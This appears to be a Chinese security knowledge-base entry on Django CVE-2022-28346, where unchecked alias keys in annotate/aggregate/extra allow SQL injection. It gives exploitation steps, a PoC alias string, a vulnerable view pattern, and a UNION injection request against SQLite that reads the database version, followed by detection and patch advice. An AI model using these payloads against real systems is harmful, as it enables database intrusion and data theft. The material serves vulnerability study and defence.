---
id: web-python-framework-django-annotate-kwargs-alias-sqli
title: Django annotate/aggregate/extra 列别名 kwargs 键 SQL 注入（CVE-2022-28346）：字典展开的键未过 check_alias 直入 SQL 别名
type: scenario
domain: web
path: web/python/framework
technique: django-annotate-kwargs-alias-sqli
aliases:
- CVE-2022-28346
- Django 列别名注入
- annotate 别名注入
- aggregate 别名注入
- extra select 注入
- kwargs 键注入
tags:
- django
- python
- sqli
- orm
- annotate
- aggregate
- extra
- alias
- kwargs
- cve-2022-28346
cve:
- CVE-2022-28346
affected_versions: Django 2.2.x < 2.2.28、3.2.x < 3.2.13、4.0.x < 4.0.4（原文/NVD 明确标注）
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V822
  verified_at: '2026-11-15T15:43:35+08:00'
  notes: 已对照原文核对 CVE-2022-28346 版本区间（2.2<2.2.28、3.2<3.2.13、4.0<4.0.4）与 NVD 截图一致；官方回归测试、SQLite UNION 回显 3.35.4 的 PoC 与截图一致；原文未给出完整视图代码，confidence 保持 medium
---

## 一句话结论

Django 受影响版本中，`QuerySet.annotate()`、`aggregate()`、`extra()` 只校验传入表达式的**值**，不校验作为 SQL 列别名的**字典键**；业务用字典展开（`**{用户输入: 表达式}`）把外部输入当别名时，键会以 `AS "<alias>"`/GROUP BY 标识符形式拼进 SQL，键里的引号、分号、注释符即可改写查询（CVE-2022-28346）。官方修复是在这些路径补上 `check_alias()`，拒绝含空白、引号、分号与 SQL 注释的别名。

## 原理

- **调用链**：`annotate(**kwargs)` → `_annotate(args, kwargs, select=True)`。`_annotate` 首先执行 `self._validate_values_are_expressions(args + tuple(kwargs.values()), method_name='annotate')`——只遍历 `kwargs.values()` 做表达式校验；随后 `annotations.update(kwargs)` 把键值对合入，再对每个 `alias, annotation` 调用 `clone.query.add_annotation(annotation, alias, ...)`。
- **别名进入 SQL 的位置**：`add_annotation()` 调用 `annotation.resolve_expression()`，后续 `resolve_ref()` 把 annotation 解析成 `Col` 等表达式并带上别名；列别名在 SELECT 列表、GROUP BY 等位置作为 SQL 标识符出现，无法用参数占位符绑定。
- **缺失的校验**：标识符类输入必须由框架用 `check_alias()`（`FORBIDDEN_ALIAS_PATTERN` 拒绝空白、引号、反引号、方括号、分号、`--`、`/*`、`*/`）把关；受影响版本中 `annotate()`/`aggregate()`/`extra()` 的别名字典键没有走这一步。`_validate_values_are_expressions()` 的注释明确说明它只用于 values，keys 不在检查范围内。
- **修复**：补丁在 `_annotate`、`aggregate`、`extra(select=...)` 等别名入口增加 `check_alias(alias)`。官方回归测试用 `crafted_alias = "injected_name\" from \"aggregation_author\"; --"` 调用 `Author.objects.aggregate(**{crafted_alias: Avg("age")})`，断言抛出 `ValueError("Column aliases cannot contain whitespace characters, quotation marks, semicolons, or SQL comments.")`。
- **原文演示**：在 SQLite 后端，别名位置用双引号包裹标识符；把 `field` 参数构造成 `demo.name") FROM "demo_user" union SELECT "22",sqlite_version(),"23" --`，闭合别名引号后用 UNION 读取 `sqlite_version()`，响应中回显 `3.35.4`，证明列别名位置可以重构查询并回显任意表达式结果。

## 触发条件

- Django 版本在受影响区间（2.2 < 2.2.28、3.2 < 3.2.13、4.0 < 4.0.4）。
- 业务把外部可控字符串作为 `annotate(**{...})`/`aggregate(**{...})` 的键（列别名），或 `extra(select={...})` 的键；键来自请求参数、JSON 字典展开等。
- 使用的数据库/引用方式与 payload 匹配：原文演示为 SQLite（双引号标识符）；PostgreSQL 用双引号、MySQL 用反引号时需相应调整闭合字符。
- 响应或日志能观察到注入结果/报错（原文演示为直接回显）。

## 利用步骤

1. 找把请求参数拼进 `annotate`/`aggregate` 别名键或 `extra(select=...)` 键的接口（如 `field = request.GET['field']; User.objects.annotate(**{field: Count('id')})`）。
2. 先用正常别名（如 `demo.name` 或普通字段名）请求，确认响应正常、调试页中可见 `AS "..."` 的别名形态与数据库引用符。
3. 构造闭合 payload：按数据库引用符用 `"`/反引号结束别名标识符，再补 `)`、`FROM` 或 `UNION` 重构查询，最后用 `--`/`#` 注释掉模板尾部。
4. 原文 SQLite 演示：`/demo/?field=demo.name") FROM "demo_user" union SELECT "22",sqlite_version(),"23" --`，响应回显 `Amount of users: 3.35.4`，证明 UNION 注入成功。
5. 替换 UNION 列数为业务查询的列数，读取表名、用户数据等；无回显时可按数据库改布尔/时间盲注。

## PoC

官方修复测试对应的危险调用形态（受影响版本中键未校验，注入成立；修复后抛 ValueError）：

```python
from django.db.models import Avg

crafted_alias = 'injected_name" from "aggregation_author"; --'
Author.objects.aggregate(**{crafted_alias: Avg("age")})
```

业务漏洞视图形态（别名键来自请求参数）：

```python
field = request.GET.get('field')
User.objects.annotate(**{field: Count('id')})
```

原文 SQLite 演示请求与回显：

```text
GET /demo/?field=demo.name") FROM "demo_user" union SELECT "22",sqlite_version(),"23" --
```

```text
Amount of users: Admin
Amount of users: 3.35.4
```

以上请求把别名 `demo.name` 用 `")` 闭合、`FROM "demo_user"` 重构查询，再 UNION 注入 `sqlite_version()`；返回的 `3.35.4` 即 SQLite 版本，说明列别名位置可注入并可回显任意查询结果。

## 变体与关联

- 变体：`extra(select={用户输入: "sql"})` 与 `aggregate(**{用户输入: 聚合表达式})` 走同类别名校验缺口，修复补丁一并覆盖。
- 变体：别名也可能进入 `GROUP BY`、`ORDER BY`、子查询别名等标识符位置，原理相同；按数据库引用符（双引号/反引号）调整闭合 payload。
- 关联：[[web-generic-sqli-django-filteredrelation-alias]]（CVE-2025-57833）是同一“别名校验缺失”家族的后继案例——`FilteredRelation` 的 JOIN 表别名漏掉 `check_alias()`；本 CVE 是列别名位置，二者触发条件与注入位置不同。
- 关联：[[web-python-framework-django-orderby-dot-column-sqli]]（CVE-2021-35042，ORDER BY 列名直拼）；[[web-python-framework-django-cve-2022-34265-extract-trunc-sqli]]（lookup_name/kind 直拼）；[[web-generic-sqli-django-orderby-filteredrelation-period-alias]]（CVE-2026-1312，ORDER BY 点号别名）。
- 边界：别名完全由服务端常量生成、或升级到修复版本（`check_alias` 生效）时不成立；不同数据库的引用符与堆叠能力影响 payload 构造。

## 检测与防御

- 修复：升级 Django 至 2.2.28、3.2.13、4.0.4 或更高版本（别名入口补 `check_alias()`）。
- 防御：不要把请求参数用作 `**kwargs` 的键/`extra(select=...)` 的键；别名使用严格白名单 `^[A-Za-z_][A-Za-z0-9_]*$`；优先使用固定常量别名。
- 检测：请求参数中出现引号、分号、`--`、`/*` 且被用作字段/别名参数；SQL 日志或调试页出现 `AS "` 后跟随 `)`、`FROM`、`UNION`、`;` 等异常结构；响应中出现 `Column aliases cannot contain...` 以外的 SQL 错误或 UNION 注入特征。
- 加固：数据库账号最小权限；对 ORM 动态 kwargs 拼装的代码做代码审计；开启 SQL 日志审计动态别名。
